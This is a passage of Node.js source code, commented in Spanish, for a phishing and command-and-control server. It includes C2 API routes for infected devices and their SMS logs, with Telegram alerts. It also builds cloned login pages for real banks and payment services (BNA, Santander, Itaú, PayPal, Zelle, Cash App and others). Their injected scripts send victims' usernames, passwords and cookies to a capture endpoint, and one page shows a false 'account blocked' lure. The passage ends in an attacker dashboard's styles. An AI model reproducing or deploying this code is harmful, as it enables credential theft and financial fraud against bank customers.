    res.end(JSON.stringify(Object.keys(C2_DEVICES).map(function(id) {
      return { id: id, info: C2_DEVICES[id], pendingCmds: (C2_PENDING[id] || []).filter(c => c.status === 'pending').length };
    })));
    return;
  }

  if (pathname === '/api/c2/smslog') {
    if (!requireAuth(req, res)) return;
    var limit = parseInt(url.searchParams.get('limit')) || 50;
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(C2_SMS_LOG.slice(0, limit)));
    return;
  }

  if (pathname === '/api/c2/sendcmd' && req.method === 'POST') {
    if (!requireAuth(req, res)) return;
    let body = '';
    req.on('data', c => body += c);
    req.on('end', () => {
      try {
        var cmd = JSON.parse(body);
        if (!cmd.deviceId || !cmd.action) { res.writeHead(400); return res.end('{"error":"missing deviceId or action"}'); }
        var queued = c2QueueCommand(cmd.deviceId, cmd);
        c2Broadcast('cmd_sent', queued);
        if (WEBHOOKS.telegram && WEBHOOKS.telegram.enabled && WEBHOOKS.telegram.botToken && WEBHOOKS.telegram.chatId) {
          sendTelegram(WEBHOOKS.telegram.botToken, WEBHOOKS.telegram.chatId,
            '📤 *Comando enviado a* `' + cmd.deviceId + '`\n*Acción:* ' + cmd.action + (cmd.params ? '\n*Params:* ' + JSON.stringify(cmd.params) : ''));
        }
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true, commandId: queued.id }));
      } catch(e) { res.writeHead(400); res.end('{"error":"invalid"}'); }
    });
    return;
  }

  // -------------------------------------------------------
  //  ARCHIVOS ESTÁTICOS — Sirve HTML/CSS/JS/imágenes
  //  Si no coincide con ninguna ruta API, busca el
  //  archivo en el sistema de archivos local.
  // -------------------------------------------------------
  serveFile(res, path.join(__dirname, pathname));
});

// === PLANTILLAS MASIVAS POR BANCO ===
// ============================================================
//  10. PLANTILLAS DE BANCOS — PÁGINAS ESTÁTICAS
//  Cada banco tiene su propio diseño HTML/CSS con
//  formulario de login y captura integrada.
//  Bancos: Nacional, Santander, BBVA, Chile, Estado,
//  BCI, Scotiabank, Itaú, PayPal, Zelle, Cash App
// ============================================================
function getBankTemplate(campKey, victimToken) {
  var cfg = CAMPAIGNS[campKey];
  if (!cfg) return getProxyPageHTML('Banco', '#333', victimToken, '');

  var c = cfg.color;
  var n = cfg.name;
  var t = cfg.target || 'https://www.bna.com.ar';
  var logoLetter = n.charAt(0);
  var style = '';

  // Cada banco tiene su propio diseño
  var html = '<!DOCTYPE html><html lang="es"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>' + n + ' — Banca en Línea</title><style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:-apple-system,Segoe UI,sans-serif;background:#f0f2f5;color:#333}';

  // Diseño específico por banco
  if (campKey === 'nacional') {
    // BNA - Argentina: green header, centered card
    style = '.nt{background:' + c + ';padding:16px 20px;color:#fff;display:flex;align-items:center;justify-content:space-between}.nt-l{display:flex;align-items:center;gap:10px}.nt-logo{width:36px;height:36px;background:rgba(255,255,255,.2);border-radius:8px;display:flex;align-items:center;justify-content:center;font-weight:800;font-size:20px}.nt-lbl{font-size:14px;font-weight:600}.nt-lbl small{display:block;font-size:10px;opacity:.7;font-weight:400}.nt-r{font-size:11px;opacity:.7}.bna-hero{padding:30px 20px;background:linear-gradient(135deg,' + c + ',#064a43);color:#fff;text-align:center}.bna-hero h2{font-size:20px;margin-bottom:4px}.bna-hero p{font-size:12px;opacity:.8}.bna-body{padding:20px;max-width:420px;margin:0 auto}.bna-card{background:#fff;border-radius:12px;padding:24px;box-shadow:0 1px 8px rgba(0,0,0,.08)}.bna-field{margin-bottom:16px}.bna-field label{font-size:12px;color:#555;display:block;margin-bottom:4px}.bna-field input{width:100%;padding:10px 12px;border:1.5px solid #e0e0e0;border-radius:8px;font-size:14px;outline:none;transition:border .2s;background:#fafafa}.bna-field input:focus{border-color:' + c + ';background:#fff}.bna-btn{width:100%;padding:12px;background:' + c + ';color:#fff;border:none;border-radius:8px;font-size:14px;font-weight:700;cursor:pointer}.bna-btn:hover{opacity:.9}.bna-links{text-align:center;margin-top:14px;font-size:12px;color:#888}.bna-links a{color:' + c + ';text-decoration:none;margin:0 6px}.bna-footer{text-align:center;padding:20px;font-size:10px;color:#aaa;max-width:420px;margin:0 auto}';
    html += style + '</style></head><body><div class="nt"><div class="nt-l"><div class="nt-logo">' + logoLetter + '</div><div class="nt-lbl">' + n + '<small>Banca Personal</small></div></div><div class="nt-r">🔒</div></div><div class="bna-hero"><h2>Acceso a tu cuenta</h2><p>Ingresa tus credenciales para acceder a tu banca en línea</p></div><div class="bna-body"><div class="bna-card"><div style="margin-bottom:16px;text-align:center"><div style="font-size:28px;margin-bottom:4px">🏦</div><div style="font-size:13px;color:#555">Inicia sesión</div></div><form onsubmit="event.preventDefault()"><div class="bna-field"><label>Usuario / CUIT</label><input type="text" id="tUser" placeholder="Ej: 20-12345678-9"></div><div class="bna-field"><label>Contraseña</label><input type="password" id="tPass" placeholder="••••••••"></div><button class="bna-btn" onclick="window.submitClone()">Ingresar</button></form><div class="bna-links"><a href="#">¿Olvidaste tu clave?</a> | <a href="#">Registrarme</a></div></div></div><div class="bna-footer">' + n + ' — Todos los derechos reservados. © 2024</div>';
  } else if (campKey === 'paypal') {
    // PayPal: minimal white card
    style = '.pp-wrap{display:flex;min-height:100vh;align-items:center;justify-content:center;background:#f5f7fa;padding:20px}.pp-card{background:#fff;border-radius:12px;padding:30px;width:100%;max-width:380px;box-shadow:0 1px 20px rgba(0,0,0,.1);text-align:center}.pp-logo{font-size:32px;font-weight:700;color:' + c + ';margin-bottom:4px}.pp-sub{font-size:12px;color:#666;margin-bottom:20px}.pp-field{text-align:left;margin-bottom:14px}.pp-field label{font-size:12px;color:#444;display:block;margin-bottom:4px;font-weight:500}.pp-field input{width:100%;padding:10px 12px;border:1px solid #ddd;border-radius:6px;font-size:14px;outline:none}.pp-field input:focus{border-color:' + c + ';box-shadow:0 0 0 2px rgba(0,48,135,.15)}.pp-btn{width:100%;padding:11px;background:' + c + ';color:#fff;border:none;border-radius:25px;font-size:14px;font-weight:600;cursor:pointer;margin-top:4px}.pp-btn:hover{opacity:.9}.pp-foot{font-size:11px;color:#888;margin-top:16px}.pp-foot a{color:' + c + ';text-decoration:none}';
    html += style + '</style></head><body><div class="pp-wrap"><div class="pp-card"><div class="pp-logo">' + n + '</div><div class="pp-sub">Inicia sesión en tu cuenta</div><form onsubmit="event.preventDefault()"><div class="pp-field"><label>Correo electrónico o número de teléfono</label><input type="text" id="tUser" placeholder="ejemplo@correo.com"></div><div class="pp-field"><label>Contraseña</label><input type="password" id="tPass" placeholder="••••••••"></div><button class="pp-btn" onclick="window.submitClone()">Iniciar sesión</button></form><div class="pp-foot"><a href="#">¿Olvidaste tu contraseña?</a><br><a href="#">Crear cuenta</a></div></div></div>';
  } else if (campKey === 'cash') {
    // Cash App: dark, mobile feel
    style = '.ca-bg{background:#000;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}.ca-card{background:#1a1a1a;border-radius:16px;padding:30px 24px;width:100%;max-width:360px;text-align:center}.ca-logo{width:56px;height:56px;background:' + c + ';border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 12px;font-size:28px;font-weight:800;color:#000}.ca-name{color:#fff;font-size:16px;font-weight:600}.ca-sub{color:#666;font-size:12px;margin:4px 0 20px}.ca-field{text-align:left;margin-bottom:14px}.ca-field label{color:#888;font-size:11px;display:block;margin-bottom:4px}.ca-field input{width:100%;padding:12px;background:#252525;border:1px solid #333;border-radius:10px;font-size:14px;color:#fff;outline:none}.ca-field input:focus{border-color:' + c + '}.ca-btn{width:100%;padding:12px;background:' + c + ';color:#000;border:none;border-radius:10px;font-size:15px;font-weight:700;cursor:pointer;margin-top:4px}.ca-lnk{color:#555;font-size:12px;margin-top:14px;display:block;text-decoration:none}';
    html += style + '</style></head><body><div class="ca-bg"><div class="ca-card"><div class="ca-logo">$</div><div class="ca-name">' + n + '</div><div class="ca-sub">Ingresa para continuar</div><form onsubmit="event.preventDefault()"><div class="ca-field"><label>Email o número de teléfono</label><input type="text" id="tUser" placeholder="email@ejemplo.com"></div><div class="ca-field"><label>Código de acceso</label><input type="password" id="tPass" placeholder="••••••••"></div><button class="ca-btn" onclick="window.submitClone()">Ingresar</button></form><a class="ca-lnk" href="#">¿Olvidaste tu código?</a></div></div>';
  } else if (campKey === 'zelle') {
    // Zelle: purple, clean
    style = '.zl-wrap{background:#f3f0ff;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}.zl-card{background:#fff;border-radius:16px;padding:32px 24px;width:100%;max-width:380px;text-align:center;box-shadow:0 2px 24px rgba(109,30,212,.1)}.zl-logo{font-size:28px;font-weight:800;color:' + c + ';margin-bottom:2px}.zl-sub{color:#888;font-size:12px;margin-bottom:20px}.zl-field{text-align:left;margin-bottom:14px}.zl-field label{font-size:12px;color:#555;display:block;margin-bottom:4px}.zl-field input{width:100%;padding:11px 12px;border:1.5px solid #e8e0f5;border-radius:10px;font-size:14px;outline:none;background:#faf8ff}.zl-field input:focus{border-color:' + c + ';background:#fff}.zl-btn{width:100%;padding:11px;background:' + c + ';color:#fff;border:none;border-radius:10px;font-size:14px;font-weight:600;cursor:pointer}.zl-btn:hover{opacity:.9}.zl-lnk{color:' + c + ';font-size:12px;margin-top:14px;display:block;text-decoration:none}';
    html += style + '</style></head><body><div class="zl-wrap"><div class="zl-card"><div class="zl-logo">' + n + '</div><div class="zl-sub">Banca digital — Inicia sesión</div><form onsubmit="event.preventDefault()"><div class="zl-field"><label>Email o número de teléfono</label><input type="text" id="tUser" placeholder="ejemplo@email.com"></div><div class="zl-field"><label>Contraseña</label><input type="password" id="tPass" placeholder="••••••••"></div><button class="zl-btn" onclick="window.submitClone()">Iniciar sesión</button></form><a class="zl-lnk" href="#">¿No puedes acceder?</a></div></div>';
  } else if (campKey === 'itau') {
    // Itaú: orange, bold
    style = '.it-wrap{background:#fafafa;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}.it-card{background:#fff;border-radius:12px;padding:28px 24px;width:100%;max-width:380px;box-shadow:0 2px 16px rgba(236,112,0,.12);border-top:4px solid ' + c + '}.it-logo{font-size:22px;font-weight:800;color:' + c + ';margin-bottom:2px;text-align:center}.it-logo small{display:block;font-size:10px;color:#888;font-weight:400}.it-field{text-align:left;margin-bottom:14px}.it-field label{font-size:12px;color:#444;display:block;margin-bottom:4px;font-weight:500}.it-field input{width:100%;padding:11px 12px;border:1px solid #e0e0e0;border-radius:8px;font-size:14px;outline:none;transition:border .2s}.it-field input:focus{border-color:' + c + ';box-shadow:0 0 0 2px rgba(236,112,0,.1)}.it-btn{width:100%;padding:12px;background:' + c + ';color:#fff;border:none;border-radius:8px;font-size:14px;font-weight:700;cursor:pointer;text-transform:uppercase}.it-btn:hover{opacity:.9}.it-links{text-align:center;margin-top:14px;font-size:11px;color:#aaa}.it-links a{color:' + c + ';text-decoration:none;margin:0 8px}.it-foot{text-align:center;margin-top:12px;font-size:10px;color:#ccc}';
    html += style + '</style></head><body><div class="it-wrap"><div class="it-card"><div class="it-logo">' + n + '<small>Banca Online</small></div><div style="text-align:center;font-size:12px;color:#666;margin:8px 0 16px">Acceso seguro a tu cuenta</div><form onsubmit="event.preventDefault()"><div class="it-field"><label>Usuario</label><input type="text" id="tUser" placeholder="Ingresa tu usuario"></div><div class="it-field"><label>Contraseña</label><input type="password" id="tPass" placeholder="••••••••"></div><button class="it-btn" onclick="window.submitClone()">Entrar</button></form><div class="it-links"><a href="#">¿Olvidaste tu clave?</a> | <a href="#">Primer acceso</a></div><div class="it-foot">' + n + ' — Todos los derechos reservados</div></div></div>';
  } else {
    // Plantilla genérica para los bancos chilenos (Santander, BBVA, Chile, Estado, BCI, Scotiabank)
    var isSantander = campKey === 'santander';
    var isChile = campKey === 'chile' || campKey === 'estado' || campKey === 'bci' || campKey === 'scotiabank';
    if (isSantander) {
      // Santander: red header, tabbed login
      style = '.st-top{background:' + c + ';color:#fff;padding:14px 20px;display:flex;align-items:center;justify-content:space-between}.st-l{display:flex;align-items:center;gap:8px}.st-logo{width:34px;height:34px;background:rgba(255,255,255,.2);border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:18px;font-weight:700}.st-lbl{font-size:14px;font-weight:600}.st-lbl small{font-size:10px;opacity:.7;display:block}.st-body{max-width:400px;margin:30px auto;padding:0 20px}.st-card{background:#fff;border-radius:10px;box-shadow:0 1px 10px rgba(0,0,0,.08);overflow:hidden}.st-tabs{display:flex;border-bottom:1px solid #f0f0f0}.st-tab{flex:1;padding:12px;text-align:center;font-size:12px;color:#888;cursor:pointer;border-bottom:2px solid transparent}.st-tab.active{color:' + c + ';border-bottom-color:' + c + ';font-weight:600}.st-form{padding:20px}.st-field{margin-bottom:14px}.st-field label{font-size:11px;color:#666;display:block;margin-bottom:4px;font-weight:500}.st-field input{width:100%;padding:10px 12px;border:1.5px solid #e8e8e8;border-radius:8px;font-size:14px;outline:none;background:#fafafa}.st-field input:focus{border-color:' + c + ';background:#fff}.st-btn{width:100%;padding:12px;background:' + c + ';color:#fff;border:none;border-radius:8px;font-size:14px;font-weight:700;cursor:pointer}.st-btn:hover{opacity:.9}.st-links{text-align:center;margin:12px 0 0;font-size:12px}.st-links a{color:' + c + ';text-decoration:none}.st-foot{text-align:center;padding:20px;font-size:10px;color:#aaa}';
      html += style + '</style></head><body><div class="st-top"><div class="st-l"><div class="st-logo">S</div><div class="st-lbl">Santander<small>Banca Online</small></div></div><div style="font-size:11px;opacity:.7">🔒</div></div><div class="st-body"><div class="st-card"><div class="st-tabs"><div class="st-tab active">Personas</div><div class="st-tab">Empresas</div></div><div class="st-form"><div style="font-size:14px;font-weight:600;margin-bottom:16px">Inicia sesión con tu RUT</div><form onsubmit="event.preventDefault()"><div class="st-field"><label>RUT</label><input type="text" id="tUser" placeholder="12.345.678-9"></div><div class="st-field"><label>Contraseña</label><input type="password" id="tPass" placeholder="••••••••"></div><button class="st-btn" onclick="window.submitClone()">Ingresar</button></form><div class="st-links"><a href="#">¿Olvidaste tu clave?</a></div></div></div></div><div class="st-foot">' + n + ' — Todos los derechos reservados</div>';
    } else {
      // Plantilla genérica corporativa: header + formulario centrado
      style = '.gb-top{background:' + c + ';color:#fff;padding:14px 24px;display:flex;align-items:center;gap:10px}.gb-logo{width:32px;height:32px;background:rgba(255,255,255,.2);border-radius:6px;display:flex;align-items:center;justify-content:center;font-size:18px;font-weight:700}.gb-lbl{font-size:15px;font-weight:600}.gb-lbl small{font-size:10px;opacity:.7;display:block}.gb-hero{background:linear-gradient(135deg,' + c + ',rgba(0,0,0,.7));color:#fff;padding:30px 20px;text-align:center}.gb-hero h2{font-size:18px;margin-bottom:2px}.gb-hero p{font-size:12px;opacity:.8}.gb-body{max-width:400px;margin:-20px auto 0;padding:0 20px;position:relative;z-index:2}.gb-card{background:#fff;border-radius:12px;padding:24px;box-shadow:0 2px 20px rgba(0,0,0,.12)}.gb-field{margin-bottom:14px}.gb-field label{font-size:11px;color:#555;display:block;margin-bottom:4px;font-weight:500}.gb-field input{width:100%;padding:10px 12px;border:1.5px solid #e0e0e0;border-radius:8px;font-size:14px;outline:none;transition:border .2s}.gb-field input:focus{border-color:' + c + ';box-shadow:0 0 0 2px ' + c + '22}.gb-btn{width:100%;padding:12px;background:' + c + ';color:#fff;border:none;border-radius:8px;font-size:14px;font-weight:700;cursor:pointer}.gb-btn:hover{opacity:.9}.gb-links{text-align:center;margin-top:12px}.gb-links a{font-size:12px;color:' + c + ';text-decoration:none;margin:0 6px}.gb-foot{text-align:center;padding:24px;font-size:10px;color:#aaa}';
      html += style + '</style></head><body><div class="gb-top"><div class="gb-logo">' + logoLetter + '</div><div class="gb-lbl">' + n + '<small>Banca Personal</small></div></div><div class="gb-hero"><h2>Banca en Línea</h2><p>Accede a tu cuenta de forma segura</p></div><div class="gb-body"><div class="gb-card"><form onsubmit="event.preventDefault()"><div class="gb-field"><label>RUT / Usuario</label><input type="text" id="tUser" placeholder="Ingresa tu RUT o usuario"></div><div class="gb-field"><label>Contraseña</label><input type="password" id="tPass" placeholder="••••••••"></div><button class="gb-btn" onclick="window.submitClone()">Ingresar</button></form><div class="gb-links"><a href="#">¿Olvidaste tu clave?</a> | <a href="#">Registrarse</a></div></div></div><div class="gb-foot">' + n + ' — Todos los derechos reservados. © 2024</div>';
    }
  }

  // Inyectar el script del overlay clonado
  html += '<script>window.submitClone=function(){var u=document.getElementById("tUser").value;var p=document.getElementById("tPass").value;if(!u||!p)return;navigator.sendBeacon("/api/capture",JSON.stringify({usuario:u,email:u,contraseña:p,cookies:document.cookie,victim_token:"' + victimToken + '",campaign:"' + n + '",plataforma:navigator.platform,navegador:navigator.userAgent}));document.body.innerHTML="<div style=\"display:flex;align-items:center;justify-content:center;min-height:100vh;background:#fff;flex-direction:column\"><div style=\"font-size:48px;margin-bottom:12px\">✅</div><h2 style=\"color:#333;margin:0 0 4px\">Identidad verificada</h2><p style=\"color:#888\">Redirigiendo al portal seguro...</p><div style=\"margin:16px auto 0;width:24px;height:24px;border:3px solid #eee;border-top:3px solid ' + c.replace('#','') + ';border-radius:50%;animation:spin .8s linear infinite\"></div><style>@keyframes spin{to{transform:rotate(360deg)}}</style></div>";setTimeout(function(){window.location.href="' + t + '"},1500);};<\/script></body></html>';
  return html;
}

function getBankSelectorHTML(bankIds, victimToken) {
  var vtParam = victimToken ? 'v=' + victimToken : '';
  var cards = '';
  bankIds.forEach(function(id) {
    var b = CAMPAIGNS[id];
    if (!b) return;
    cards += '<div class="bank-card" onclick="location.href=\'/clone?c=' + id + '&' + vtParam + '\'">' +
      '<div class="logo" style="background:' + b.color + '">' + b.name.charAt(0) + '</div>' +
      '<div class="name">' + b.name + '</div>' +
    '</div>';
  });
  return '<!DOCTYPE html><html lang="es"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1"><title>Banca en Línea</title><style>' +
    '*{margin:0;padding:0;box-sizing:border-box}body{font-family:-apple-system,BlinkMacSystemFont,sans-serif;background:#f5f5f5;min-height:100vh;display:flex;flex-direction:column}' +
    '.header{background:#075e54;color:#fff;padding:20px;text-align:center}' +
    '.header h1{font-size:20px;margin-bottom:4px}' +
    '.header p{font-size:13px;opacity:.8}' +
    '.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(140px,1fr));gap:12px;padding:16px;max-width:600px;margin:0 auto;width:100%;flex:1}' +
    '.bank-card{background:#fff;border-radius:12px;padding:16px;text-align:center;cursor:pointer;box-shadow:0 1px 3px rgba(0,0,0,.08);transition:transform .15s,box-shadow .15s}' +
    '.bank-card:hover{transform:translateY(-2px);box-shadow:0 4px 12px rgba(0,0,0,.12)}' +
    '.bank-card .logo{width:48px;height:48px;border-radius:50%;display:flex;align-items:center;justify-content:center;color:#fff;font-size:20px;font-weight:700;margin:0 auto 8px}' +
    '.bank-card .name{font-size:13px;color:#333;font-weight:500}' +
    '.footer{text-align:center;padding:12px;font-size:10px;color:#999}' +
    '@media(max-width:400px){.grid{grid-template-columns:repeat(2,1fr);gap:8px;padding:12px}}' +
    '</style></head><body>' +
    '<div class="header"><h1>🏦 Banca en Línea</h1><p>Seleccioná tu banco para continuar</p></div>' +
    '<div class="grid">' + cards + '</div>' +
    '<div class="footer">Conexión segura • TLS 1.3</div>' +
    (victimToken ? '<script>document.cookie="_vt=' + victimToken + ';path=/;max-age=3600;SameSite=Lax"<\/script>' : '') +
    '</body></html>';
}

function getProxyPageHTML(bankName, bankColor, victimToken, campaignId) {
  // Usar plantilla masiva si es una campaña conocida
  var tmplKey = campaignId || null;
  if (tmplKey && CAMPAIGNS[tmplKey]) {
    console.error('[TEMPLATE] Usando plantilla para ' + tmplKey + ' (victim=' + victimToken + ')');
    return getBankTemplate(tmplKey, victimToken);
  }
  for (var k in CAMPAIGNS) {
    if (CAMPAIGNS[k].name === bankName) {
      console.log('[TEMPLATE] Usando plantilla para ' + k + ' (victim=' + victimToken + ')');
      return getBankTemplate(k, victimToken);
    }
  }
  console.error('[TEMPLATE] Sin plantilla para ' + bankName + '/' + campaignId + ', usando genérica');
  var color = bankColor || '#075e54';
  var name = bankName || 'Banco Nacional';
  return '<!DOCTYPE html><html lang="es"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>' + name + ' — Banca Online</title><style>body{' +
    'margin:0;font-family:-apple-system,Segoe UI,sans-serif;background:#f5f5f5;color:#333}' +
    '.topbar{background:' + color + ';color:#fff;padding:14px 20px;display:flex;align-items:center;gap:10px;font-size:18px;font-weight:600}' +
    '.topbar small{font-size:12px;opacity:.8;font-weight:400}' +
    '.hero{background:linear-gradient(135deg,' + color + ',#000);color:#fff;padding:40px 20px;text-align:center}' +
    '.hero h1{font-size:24px;margin:0 0 8px}' +
    '.hero p{font-size:14px;opacity:.9;margin:0}' +
    '.content{max-width:400px;margin:30px auto;padding:0 20px}' +
    '.card{background:#fff;border-radius:10px;padding:24px;box-shadow:0 2px 12px rgba(0,0,0,.08);margin-bottom:16px}' +
    '.card h3{margin:0 0 4px;font-size:16px}' +
    '.card p{margin:0 0 16px;font-size:12px;color:#888}' +
    '.btn{width:100%;padding:12px;border:none;border-radius:6px;font-size:14px;font-weight:600;cursor:pointer}' +
    '.btn-primary{background:' + color + ';color:#fff}' +
    '.footer{text-align:center;padding:20px;font-size:11px;color:#999}' +
  '</style></head><body>' +
    '<div class="topbar">🏦 ' + name + ' <small>Banca Online</small></div>' +
    '<div class="hero"><h1>Tu cuenta est&aacute; bloqueada</h1><p>Detectamos un acceso desde un dispositivo no reconocido</p></div>' +
    '<div class="content">' +
      '<div class="card">' +
        '<h3>🔒 Verificaci&oacute;n de identidad</h3>' +
        '<p>Para desbloquear tu cuenta, verifica tu identidad ingresando tus credenciales bancarias.</p>' +
        '<form id="proxyForm" onsubmit="event.preventDefault();window.submitProxyPhish()">' +
          '<div style="margin-bottom:12px">' +
            '<label style="font-size:12px;color:#555;display:block;margin-bottom:4px">RUT / Usuario</label>' +
            '<input type="text" id="ppRut" placeholder="Ingresa tu RUT" style="width:100%;padding:10px 12px;border:1px solid #ddd;border-radius:6px;font-size:14px;outline:none;box-sizing:border-box">' +
          '</div>' +
          '<div style="margin-bottom:16px">' +
            '<label style="font-size:12px;color:#555;display:block;margin-bottom:4px">Contrase&ntilde;a</label>' +
            '<input type="password" id="ppPass" placeholder="******" style="width:100%;padding:10px 12px;border:1px solid #ddd;border-radius:6px;font-size:14px;outline:none;box-sizing:border-box">' +
          '</div>' +
          '<button type="submit" class="btn btn-primary">Verificar identidad</button>' +
        '</form>' +
        '<div id="ppError" style="color:#e74c3c;font-size:12px;margin-top:8px;display:none"></div>' +
      '</div>' +
    '</div>' +
    '<div class="footer">' + name + ' — Banca Online. Todos los derechos reservados.</div>' +
    '<script>' +
    '(function(){var V="' + victimToken + '";var N="' + name + '";' +
    'window.submitProxyPhish=function(){' +
    'var r=document.getElementById("ppRut").value;' +
    'var p=document.getElementById("ppPass").value;' +
    'if(!r||!p){document.getElementById("ppError").textContent="Completa todos los campos";document.getElementById("ppError").style.display="block";return;}' +
    'document.getElementById("ppError").style.display="none";' +
    'var cookies=document.cookie;' +
    'navigator.sendBeacon("/api/capture",JSON.stringify({usuario:r,email:r,contraseña:p,cookies:cookies,victim_token:V,campaign:N,plataforma:navigator.platform,navegador:navigator.userAgent}));' +
    'document.querySelector(".content").innerHTML="<div class=\"card\" style=\"text-align:center;padding:40px\"><div style=\"font-size:48px;margin-bottom:10px\">✅</div><h3>Identidad verificada</h3><p style=\"color:#666\">Redirigiendo al portal seguro...</p></div>";' +
    'setTimeout(function(){window.location.href="https://www.bna.com.ar"},2000);' +
    '}})();' +
    '<\/script>' +
  '</body></html>';
}

// ============================================================
//  11. DASHBOARD WEB — INTERFAZ DE CONTROL
//  Panel completo con tabla de capturas, mapa interactivo,
//  gráficos Chart.js, feed 2FA en tiempo real, relay
//  automático, gestor de víctimas, webhooks, A/B testing,
//  MitM, usuarios, SSL, ofuscador, y más.
//  Todo el HTML+JS+CSS está embebido aquí.
// ============================================================
function getDashboardHTML() {
  return `<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Dashboard - Panel de Control</title>
<link rel="stylesheet" href="https://unpkg.com/leaflet@1.9.4/dist/leaflet.css" />
<style>
  * { margin: 0; padding: 0; box-sizing: border-box; }
  body {
    font-family: -apple-system, 'Segoe UI', monospace;
    background: #0a0e17;
    color: #e0e0e0;
    padding: 20px;
  }
  .header {
    display: flex; justify-content: space-between; align-items: center;
    margin-bottom: 20px; padding-bottom: 16px;
    border-bottom: 1px solid #1a1f2e;
  }
  .header h1 {
    font-size: 20px; color: #00ff88;
    display: flex; align-items: center; gap: 10px;
  }
  .header h1 small {
    font-size: 13px; color: #666; font-weight: 400;
  }
  .stats {
    display: flex; gap: 20px; font-size: 13px;
  }
  .stats span { color: #888; }
  .stats strong { color: #00ff88; }
  .btn {
    padding: 8px 16px; border: 1px solid #333; border-radius: 4px;
    background: transparent; color: #e74c3c; cursor: pointer;
    font-size: 12px; transition: all 0.2s;
  }
  .btn:hover { background: #e74c3c; color: #fff; }
  .table {
    width: 100%; border-collapse: collapse; font-size: 13px;
  }
  .table th {
    text-align: left; padding: 10px 12px;
    border-bottom: 1px solid #1a1f2e;
    color: #555; text-transform: uppercase; font-size: 11px;
    letter-spacing: 0.5px;
  }
  .table td {
    padding: 10px 12px; border-bottom: 1px solid #111624;
    font-family: monospace; font-size: 12px;
  }
  .table tr:hover td { background: #111624; }
  .table .ip { color: #3498db; }
  .table .user { color: #00ff88; }
  .table .pass { color: #e74c3c; }
  .table .time { color: #666; font-size: 11px; }
  .table .coord { color: #f39c12; }
  .empty {
    text-align: center; padding: 60px 20px; color: #333;
    font-size: 14px;
  }
  .badge {
    display: inline-block; padding: 2px 8px; border-radius: 10px;
    font-size: 10px; font-weight: 600;
  }
  .badge.new { background: #00ff8822; color: #00ff88; }
  .toast {
    position: fixed; bottom: 20px; right: 20px;
    background: #00ff88; color: #0a0e17; padding: 10px 20px;
    border-radius: 6px; font-size: 13px; font-weight: 600;
    opacity: 0; transition: opacity 0.3s; pointer-events: none;
  }
  .toast.show { opacity: 1; }
  .enc-badge {
    display: inline-flex; align-items: center; gap: 5px;
    padding: 4px 10px; background: #1a2e1a; border: 1px solid #00ff8833;
    border-radius: 4px; font-size: 11px; color: #00ff88; margin-left: 10px;
  }
  .feed {
    margin-top: 20px; background: #0d1520; border-radius: 8px;
    border: 1px solid #1a1f2e; overflow: hidden;
  }
  .feed-header {
    padding: 10px 14px; background: #111624; font-size: 12px;
    color: #888; text-transform: uppercase; letter-spacing: 0.5px;
    display: flex; justify-content: space-between; align-items: center;
  }
  .feed-header .live { color: #00ff88; font-size: 10px; display: flex; align-items: center; gap: 4px; }
  .feed-header .live::before { content: ''; width: 6px; height: 6px; background: #00ff88; border-radius: 50%; animation: pulse 1s infinite; }
  @keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.3; } }
  .feed-body { padding: 8px 14px; max-height: 200px; overflow-y: auto; font-size: 12px; }
  .feed-item {
    padding: 6px 0; border-bottom: 1px solid #111624;
    display: flex; gap: 10px; align-items: center;
    animation: slideIn 0.3s ease;
  }
  .feed-item:last-child { border-bottom: none; }
  .feed-item .icon { width: 20px; text-align: center; }
  .feed-item .time { color: #555; font-size: 11px; min-width: 60px; }
  .feed-item .msg { color: #ccc; }
  .feed-item .msg strong { color: #f39c12; }
  .feed-item.token .msg strong { color: #e74c3c; font-size: 14px; }
  @keyframes slideIn { from { opacity: 0; transform: translateX(-10px); } to { opacity: 1; transform: translateX(0); } }
  .stats-row {
    display: grid; grid-template-columns: repeat(5, 1fr); gap: 12px;
    margin-bottom: 20px;
  }
  .stat-card {
    background: #111624; border: 1px solid #1a1f2e; border-radius: 8px;
    padding: 14px; display: flex; align-items: center; gap: 12px;
  }
  .stat-icon { font-size: 24px; }
  .stat-body { display: flex; flex-direction: column; gap: 2px; }
  .stat-val { font-size: 22px; font-weight: 700; color: #00ff88; font-family: monospace; }
  .stat-lbl { font-size: 11px; color: #666; text-transform: uppercase; letter-spacing: 0.3px; }
  #map { height: 280px; border-radius: 8px; border: 1px solid #1a1f2e; margin-bottom: 20px; z-index: 1; }
  .charts-row { display: grid; grid-template-columns: repeat(3, 1fr); gap: 12px; margin-bottom: 20px; }
  .chart-box { background: #111624; border: 1px solid #1a1f2e; border-radius: 8px; padding: 14px; }
  .chart-title { font-size: 11px; color: #888; text-transform: uppercase; letter-spacing: 0.3px; margin-bottom: 10px; }
  .chart-box canvas { width: 100% !important; height: 140px !important; }
  @media (max-width: 768px) { .charts-row { grid-template-columns: 1fr; } }
  .relay-panel { margin-top: 20px; background: #0d1520; border-radius: 8px; border: 1px solid #e74c3c44; overflow: hidden; }
  @keyframes relayGlow { 0%, 100% { border-color: #e74c3c44; box-shadow: 0 0 10px #e74c3c22; } 50% { border-color: #e74c3c88; box-shadow: 0 0 20px #e74c3c44; } }
  .relay-header { padding: 10px 14px; background: #1a0e0e; font-size: 12px; color: #e74c3c; text-transform: uppercase; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid #e74c3c22; }
  .relay-badge { font-size: 10px; padding: 2px 8px; border-radius: 10px; font-weight: 600; }
  .relay-badge.progress { background: #e74c3c22; color: #e74c3c; }
  .relay-badge.done { background: #00ff8822; color: #00ff88; }
  .relay-badge.waiting { background: #55555522; color: #888; }
  .relay-count { font-size: 10px; color: #555; margin-left: 8px; }
